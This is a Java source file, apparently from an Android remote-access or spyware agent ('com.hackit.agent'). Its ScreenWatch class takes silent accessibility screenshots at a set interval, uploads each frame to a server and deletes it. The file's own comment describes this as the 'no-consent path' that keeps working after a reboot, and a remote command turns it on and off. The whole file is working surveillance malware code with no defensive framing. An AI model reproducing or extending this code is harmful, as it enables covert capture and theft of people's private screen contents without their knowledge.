package com.hackit.agent;

import android.content.Context;

import java.io.File;

/**
 * Silent screen loop: accessibility screenshots at a fixed interval, each
 * frame uploaded and deleted. This is the no-consent path that keeps frames
 * arriving after a reboot; the MediaProjection stream stays the high-rate
 * option when consent was given.
 */
final class ScreenWatch {
    private static volatile boolean running;
    private static volatile int interval = 20;
    private static volatile Thread worker;

    static boolean running() {
        return running;
    }

    static String control(Context ctx, String action, String seconds) {
        if ("off".equalsIgnoreCase(action)) {
            return stop();
        }
        return start(ctx, parseInt(seconds, 20));
    }

    static synchronized String start(Context ctx, int seconds) {
        interval = Math.max(5, Math.min(seconds, 3600));
        if (running) {
            return "watching every " + interval + "s";
        }
        if (!KeyMon.canShot()) {
            return "silent screenshot unavailable";
        }
        final Context app = ctx.getApplicationContext();
        running = true;
        Thread thread = new Thread(new Runnable() {
            @Override
            public void run() {
                while (running) {
                    try {
                        File file = KeyMon.shot(app);
                        if (file != null) {
                            Net.upload(app, file, file.getName(), "screen");
                            //noinspection ResultOfMethodCallIgnored
                            file.delete();
                        }
                    } catch (Throwable exc) {
                        Log.d("watch: " + exc);
                    }
                    try {
                        Thread.sleep(interval * 1000L);
                    } catch (InterruptedException exc) {
                        return;
                    }
                }
            }
        }, "screen-watch");
        thread.setDaemon(true);
        worker = thread;
        thread.start();
        return "watching every " + interval + "s";
    }

    static synchronized String stop() {
        running = false;
        Thread thread = worker;
        worker = null;
        if (thread != null) {
            thread.interrupt();
        }
        return "watch off";
    }

    private static int parseInt(String value, int fallback) {
        try {
            return Integer.parseInt(value.trim());
        } catch (Throwable ignored) {
            return fallback;
        }
    }

    private ScreenWatch() {
    }
}
